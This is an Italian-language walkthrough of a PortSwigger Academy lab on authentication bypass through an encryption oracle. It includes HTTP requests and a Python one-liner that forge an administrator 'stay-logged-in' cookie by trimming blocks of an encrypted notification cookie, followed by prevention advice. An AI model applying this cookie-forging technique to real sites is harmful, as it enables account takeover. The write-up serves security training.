# Lab 11 — Bypass autenticazione tramite oracle di cifratura

![Status](https://img.shields.io/badge/Status-Solved-2ea44f?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

**Italiano** · [English](../en/business-logic/11-authentication-bypass-via-encryption-oracle.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato (con walkthrough video) |
| **Livello** | Practitioner |
| **Tempo effettivo** | — |
| **Note sessione** | Risolto seguendo il video di Rana Khalil per mancanza di basi su cifratura a blocchi (AES/padding). Non riproducibile da solo e nessun ulteriore tempo investito visto il basso ROI verso VDP SaaS B2B/AI 2027. Portato comunque a casa il colpo d'occhio per riconoscere a occhio quando due informazioni diverse sono cifrate allo stesso modo. |
| **Strumento** | Burp Suite Community (`Repeater`, `Decoder`) + Python 3 |
| **Classe** | Encryption Oracle / Block Cipher Reuse (Business Logic) |

## 📌 Sintesi

L'applicazione riutilizza la stessa chiave e la stessa cifratura a
blocchi sia per il cookie di autenticazione (`stay-logged-in`) sia
per il cookie dei messaggi di notifica (`notification`). Inserendo
un'email costruita ad hoc nel form dei commenti si sfrutta la pagina
come oracle di cifratura, si tagliano i primi byte grezzi del
prefisso fisso e si sostituisce il cookie `stay-logged-in`.

Chiuso tramite il video walkthrough di Rana Khalil: al momento non
ho le basi di crittografia applicata per rifarlo in autonomia e
scelgo di non investirci altro tempo perché nei SaaS moderni è raro
(sessioni server-side opache, JWT firmati o AES-GCM). Resta invece
acquisita l'abilità trasferibile: notare a colpo d'occhio due
valori opachi cifrati con lo stesso meccanismo/formato.

## 🔍 Meccanismo e Attacco

* **Osservazione:** `notification` e `stay-logged-in` (dopo
  `URL-decode` e `Base64-decode`) sono entrambi opachi e multipli
  di 16 byte, senza firma di integrità. Il banner riflette il
  testo decifrato con prefisso fisso `Invalid email address: `
  (23 byte).
* **Setup:** `Intercept OFF`, login con `Stay logged in` attivo,
  invio commento con email non valida preceduta da 9 byte di
  padding (`xxxxxxxxx`) per allineare `administrator:<timestamp>`
  al confine dei 32 byte (2 blocchi da 16 byte).

```http
# 1. Oracle di cifratura (POST /post/comment -> Set-Cookie: notification)
POST /post/comment HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&postId=10&comment=test&name=test&email=xxxxxxxxxadministrator:<timestamp>

# 2. Taglio dei primi 32 byte grezzi (NON dalla stringa Base64)
# python3 -c 'import urllib.parse, base64;
# raw = base64.b64decode(urllib.parse.unquote("<notification-cookie>"));
# print(urllib.parse.quote(base64.b64encode(raw[32:]).decode(), safe=""))'

# 3. Swap sul cookie di autenticazione rimuovendo session
GET /my-account HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: stay-logged-in=<forged-stay-logged-in>
```

## 🔧 Prevenzione e Note VDP

* **Prevenzione:** usare cifratura autenticata (es. AES-GCM) o
  HMAC, separare le chiavi per funzionalità diverse e preferire
  sessioni server-side opache.
* **Nota VDP:** non perdere tempo su padding/taglio blocchi AES a
  mano; nei target reali controlla invece subito in `Decoder` se
  due token provenienti da feature diverse condividono formato o
  codifica e distingui encoding, cifratura e firma.
